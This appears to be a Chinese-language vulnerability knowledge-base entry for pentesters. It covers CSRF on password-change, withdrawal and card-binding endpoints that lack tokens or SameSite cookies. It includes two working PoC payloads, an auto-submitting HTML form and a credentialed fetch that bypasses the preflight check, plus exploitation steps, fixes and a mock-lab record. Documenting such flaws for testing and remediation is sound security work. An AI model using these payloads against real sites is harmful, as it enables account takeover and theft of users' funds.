---
title: CSRF（无 token 的提现/改密/绑卡）
cve: 无（实现缺陷）
severity: high
cvss: 8.0
product: 自研会员中心（Cookie 会话）
versions: 任意
ports: 80, 443
keywords: csrf, 跨站, 提现, 改密, 绑卡, token
entry: 关键操作缺 CSRF token 且 SameSite 未设
verified: false
sources: 公开资料整理（实现缺陷类）
mock_verified: true
---

## 指纹

- 关键请求（提现/改密/绑卡）只有 Cookie，无 `csrf`/`token` 参数；
- 响应 `Set-Cookie` 无 `SameSite`。

## 前置条件

- 受害者登着目标站；攻击者能诱导其访问页面。

## PoC

```html
<!-- attacker 页面：自动提交改密 -->
<form id="f" action="https://target/api/user/updatePwd" method="POST"
      enctype="application/x-www-form-urlencoded">
  <input name="newPwd" value="Passw0rd!2026">
  <input name="uid" value="1001">
</form>
<script>document.getElementById('f').submit()</script>
```

```html
<!-- 或 JSON 接口：用 fetch + text/plain 绕过 preflight -->
<script>
fetch('https://target/api/withdraw/apply', {
  method:'POST', credentials:'include',
  headers:{'Content-Type':'text/plain'},
  body:JSON.stringify({amount:100, bankId:9})
})
</script>
```

```bash
# 判定：自己登录后打开页面，账号被改/提现单生成 = 命中
```

## 利用步骤

1. 先确认无 token、无 SameSite；
2. 本地起页面自测（自己账号）；
3. 命中后评估操作危害（改密/提现/绑卡）；
4. 证据：请求抓包 + 服务端状态变化。

## 修复与缓解

- 关键操作加 CSRF token（一次性）+ `SameSite=Lax/Strict`；校验 Origin/Referer。

## 参考

- OWASP CSRF 防护；CWE-352。

## 实测记录（本地 mock 靶场 · 2026-11-17）
判据已在 `_lab/verify_v3.py` 复现（mock 环境，非真实产品）；真实目标仍需按 README-VERIFIED-BACKLOG 复验。

## 证据与定级（通用口径）

| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |

## 判据速查（从正文抽取）

| 可观测点 | 说明 |
|---|---|
| 响应 Set-Cookie 无 SameSite。 | 见正文 |
| 3. 命中后评估操作危害（改密/提现/绑卡）； | 见正文 |
